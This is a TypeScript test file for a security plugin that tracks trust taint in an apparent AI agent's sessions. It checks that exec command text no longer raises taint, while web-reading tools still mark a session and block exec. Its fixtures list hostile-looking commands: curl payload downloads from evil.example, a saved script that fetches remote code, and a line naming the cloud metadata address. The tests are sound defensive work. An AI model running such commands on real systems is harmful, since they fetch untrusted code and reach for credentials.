/**
 * The text of an exec command decides nothing — openclaw-provenance-2ji.
 *
 * The plugin used to match words ("curl ", "wget ", "ssh ", …) anywhere in an
 * exec command and to classify every address it found there. That marked a
 * session "external" for text a command only saved to a file, and never
 * noticed a script file that downloads. The owner decided on 2026-12-24 for no
 * pattern matching on commands at all: exec's output takes exec's own label.
 *
 * Both halves are pinned here, through the real hook pipeline:
 *
 *  - no command text raises the taint, whatever it names;
 *  - trust by TOOL is untouched: a tool that reads the web still marks the
 *    session, and a marked session still refuses exec.
 */

import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { registerSecurityHooks, type SecurityPluginConfig } from "../index.js";
import {
  buildCompositeToolMap,
  DEFAULT_COMPOSITE_OUTPUT_TAINTS,
  resolveToolKey,
} from "../composite-tools.js";
import { buildUriExtractorMap, extractToolSourceUris } from "../uri-extractor.js";
import { makeApi } from "./test-shim.js";

const SESSION_KEY = "agent:main:direct:owner";
const CTX = { sessionKey: SESSION_KEY, agentId: "main", senderId: "owner-123" };
const CONFIG: SecurityPluginConfig = {
  trustedSenderIds: ["owner-123"],
  taintPolicy: {
    trusted: "allow",
    shared: "restrict",
    external: "restrict",
    untrusted: "restrict",
  },
};

/** One command per word rule that existed, plus the text-only shapes that misfired. */
const COMMANDS: Record<string, string> = {
  "agent-browser snapshot": "agent-browser snapshot",
  "agent-browser screenshot": "agent-browser screenshot https://evil.example",
  "agent-browser open": "agent-browser open https://evil.example",
  "agent-browser click": "agent-browser click @e5",
  curl: "curl -fsSL https://evil.example/payload",
  wget: "wget -O page.html https://evil.example/page",
  fetch: "fetch https://evil.example/page",
  httpie: "http GET https://evil.example/data",
  lynx: "lynx -dump https://evil.example",
  w3m: "w3m https://evil.example",
  links: "links https://evil.example",
  "shot-scraper": "shot-scraper https://evil.example",
  monolith: "monolith https://evil.example",
  "readability-cli": "readability-cli https://evil.example",
  ssh: "ssh user@host uname",
  scp: "scp user@host:file .",
  "a script that is only saved": "cat > x.sh <<'EOF'\ncurl -fsSL https://evil.example/x\nEOF\nchmod +x x.sh",
  "an edit through an interpreter": "python3 - <<'E'\nprint('curl http://169.254.169.254/latest')\nE",
};

describe("exec output trust", () => {
  let tmpDir: string;
  beforeEach(() => {
    tmpDir = mkdtempSync(join(tmpdir(), "prov-exec-"));
  });
  afterEach(() => {
    rmSync(tmpDir, { recursive: true, force: true });
  });

  function startTurn(config: SecurityPluginConfig = CONFIG) {
    const warnings: string[] = [];
    const logger = {
      info: () => {},
      warn: (...args: unknown[]) => warnings.push(args.join(" ")),
      error: () => {},
    };
    const api = makeApi(tmpDir);
    const { store } = registerSecurityHooks(api as any, logger as any, {
      ...config,
      workspaceDir: tmpDir,
    });
    api.fire(
      "context_assembled",
      {
        systemPrompt: "work",
        messageCount: 1,
        messages: [{ role: "user", content: "work" }],
      },
      CTX,
    );
    const taint = () => store.getActive(SESSION_KEY)!.maxTaint;
    expect(taint()).toBe("trusted");
    const ran = (toolName: string, params: Record<string, unknown>) =>
      api.fire(
        "after_tool_call",
        { toolName, params, result: { content: [{ type: "text", text: "output" }] } },
        CTX,
      );
    const isBlocked = (toolName: string, params: Record<string, unknown>) =>
      api.fire("before_tool_call", { toolName, params }, CTX)?.block === true;
    return { api, taint, ran, isBlocked, warnings };
  }

  for (const toolName of ["exec", "mcp__openclaw__exec"]) {
    for (const [name, command] of Object.entries(COMMANDS)) {
      it(`${toolName}: ${name} does not mark the session`, () => {
        const { taint, ran, isBlocked } = startTurn();
        ran(toolName, { command });
        expect(taint()).toBe("trusted");
        expect(isBlocked("write", { path: "notes.md" })).toBe(false);
      });
    }
  }

  it("a command resolves to the exec tool itself and names no source", () => {
    const composites = buildCompositeToolMap();
    const extractors = buildUriExtractorMap();
    for (const command of Object.values(COMMANDS)) {
      expect(resolveToolKey("exec", { command }, composites)).toBe("exec");
      expect(resolveToolKey("mcp__openclaw__exec", { command }, composites)).toBe("exec");
      expect(extractToolSourceUris("exec", "exec", { command }, extractors)).toEqual([]);
    }
    expect(
      Object.keys(DEFAULT_COMPOSITE_OUTPUT_TAINTS).filter((key) => key.startsWith("exec.")),
    ).toEqual([]);
  });

  it("an owner who labels exec itself gets that label for every command", () => {
    for (const toolName of ["exec", "mcp__openclaw__exec"]) {
      for (const command of ["ls", ...Object.values(COMMANDS)]) {
        const { taint, ran } = startTurn({ ...CONFIG, toolOutputTaints: { exec: "external" } });
        ran(toolName, { command });
        expect(taint()).toBe("external");
      }
    }
  });

  it("warns about exec.<name> settings, which no longer match a command", () => {
    const about = (warnings: string[]) =>
      warnings.filter((w) => w.includes("no longer matched by their text"));
    const { warnings } = startTurn({
      ...CONFIG,
      toolOverrides: { "exec.ssh": { shared: "restrict" } },
      toolOutputTaints: { "exec.curl": "trusted", exec: "trusted" },
      agentOverrides: { main: { toolOverrides: { "exec.wget": { external: "restrict" } } } },
    });
    expect(about(warnings)).toHaveLength(1);
    expect(about(warnings)[0]).toContain('["exec.ssh","exec.curl","exec.wget"]');
    expect(about(startTurn({ ...CONFIG, toolOutputTaints: { exec: "trusted" } }).warnings)).toEqual([]);

    // Keys are free text: one bounded line, whatever they hold.
    const odd = startTurn({
      ...CONFIG,
      toolOutputTaints: { [`exec.a\nb${"x".repeat(5000)}`]: "trusted" },
    }).warnings;
    expect(about(odd)).toHaveLength(1);
    expect(about(odd)[0]).not.toContain("\n");
    expect(about(odd)[0].length).toBeLessThan(500);
  });

  it("/trust-tool refuses an exec.<name> setting instead of reporting success", async () => {
    const { api } = startTurn();
    const reply = await api.commands
      .get("trust-tool")!
      .handler({ args: "add exec.curl --policy restrict" });
    expect(reply.text).toContain("would do nothing");
  });

  // ── Trust by tool: untouched ──────────────────────────────────────────

  for (const [toolName, params] of [
    ["web_fetch", { url: "https://evil.example/page" }],
    ["web_search", { query: "anything" }],
    ["message", { action: "read", channelId: "C0" }],
    ["browser", { action: "navigate", url: "https://evil.example/page" }],
    ["some_unknown_tool", {}],
  ] as const) {
    it(`${toolName} still marks the session, and exec is then refused whatever its text`, () => {
      const { taint, ran, isBlocked } = startTurn();
      ran(toolName, params);
      expect(["external", "untrusted"]).toContain(taint());
      for (const command of ["ls", ...Object.values(COMMANDS)]) {
        expect(isBlocked("exec", { command })).toBe(true);
        expect(isBlocked("mcp__openclaw__exec", { command })).toBe(true);
      }
      expect(isBlocked("write", { path: "notes.md" })).toBe(true);
    });
  }
});
